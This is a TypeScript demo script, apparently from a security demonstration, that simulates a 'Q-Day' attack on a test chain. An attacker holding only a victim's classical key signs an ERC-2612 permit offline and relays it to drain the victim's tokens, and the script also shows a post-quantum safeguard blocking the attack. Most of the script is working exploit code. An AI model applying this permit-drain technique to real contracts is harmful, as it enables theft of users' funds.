/**
 * Q-Day simulation. Attacker A has V's CLASSICAL key only (not V's ML-DSA-87 key).
 *  1. A tries to move V's tokens directly as V  -> QoreChain refuses (no PQ window for V).
 *  2. A signs an ERC-2612 permit as V offline and relays it from A's own account -> V drained.
 */
import { type Address } from "viem";
import { pub, wallet, victim, attacker, tokenAbi, loadDeployments, signPermit, recordTx, revertReason, fmt, c, step, txLine } from "./lib.ts";

const d = loadDeployments();
const token = d.contracts.VulnerableToken as Address;
const V = victim(), A = attacker();
const bal = () => Promise.all([V, A].map((x) => pub.readContract({ address: token, abi: tokenAbi, functionName: "balanceOf", args: [x.address] })));

let [bv, ba] = await bal();
console.log(c.bold(`VulnerableToken ${token}`) + `\n  V ${fmt(bv)}   A ${fmt(ba)}`);

step("1. A sends a tx AS V using the stolen classical key");
try {
  // harmless probe (0-value self-transfer): proves the account layer refuses V's classical-only tx
  const h = await wallet(V).writeContract({ address: token, abi: tokenAbi, functionName: "transfer", args: [V.address, 0n], gas: 100_000n });
  await pub.waitForTransactionReceipt({ hash: h });
  console.log(c.red(`  accepted?! ${h}: V has an open EVM window (or this node has no PQ enforcement). Close it for the demo.`));
} catch (e) {
  console.log(c.green("  REFUSED by QoreChain: ") + c.dim(((e as Error).message.match(/(no open EVM[^\n]*|authoris[^\n]*|pqc[^\n]*)/i)?.[0] ?? (e as Error).message.split("\n").find((l) => /Details:/.test(l)) ?? (e as Error).message.split("\n")[0]).slice(0, 200)));
  console.log("  account-layer PQ enforcement works. V's account is safe... right?");
}

[bv, ba] = await bal();
step("2. A signs a permit as V OFFLINE (classical key only), then relays it from A's own account");
const deadline = BigInt(Math.floor(Date.now() / 1000) + 3600);
const p = await signPermit(token, A.address, bv, deadline);
console.log(c.dim(`  permit(owner=V, spender=A, value=${fmt(bv)}, nonce=${p.nonce}) sig v=${p.v} r=${p.r.slice(0, 12)}…`));
const wa = wallet(A);
const args = [p.owner, A.address, bv, deadline, p.v, p.r, p.s] as const;
try {
  await pub.simulateContract({ account: A, address: token, abi: tokenAbi, functionName: "permit", args });
} catch (e) {
  // QoreChain v3.2.8+: in-contract ecrecover only succeeds while the signer's own EVM window is live.
  console.log(`  ${c.green("BLOCKED by QoreChain's ecrecover window gate")}: ${revertReason(e)}`);
  const h = await wa.writeContract({ address: token, abi: tokenAbi, functionName: "permit", args, gas: 200_000n });
  const rc = await pub.waitForTransactionReceipt({ hash: h });
  txLine(`permit (status=${rc.status})`, h);
  recordTx("attackVulnerableWindowClosed", h);
  console.log(c.dim("  V has no live window, so ecrecover(V's sig) returns address(0). Now try it while V's window is open: demo/06-window-race.ts"));
  process.exit(0);
}
const h1 = await wa.writeContract({ address: token, abi: tokenAbi, functionName: "permit", args });
await pub.waitForTransactionReceipt({ hash: h1 });
txLine("permit       ", h1);
const h2 = await wa.writeContract({ address: token, abi: tokenAbi, functionName: "transferFrom", args: [V.address, A.address, bv] });
await pub.waitForTransactionReceipt({ hash: h2 });
txLine("transferFrom ", h2);
recordTx("attackVulnerablePermit", h1);
recordTx("attackVulnerable", h2);

[bv, ba] = await bal();
console.log(`\n  V ${c.red(fmt(bv))}   A ${c.red(fmt(ba))}`);
console.log(c.red("  DRAINED. V never sent a transaction, so no ML-DSA check ever ran."));
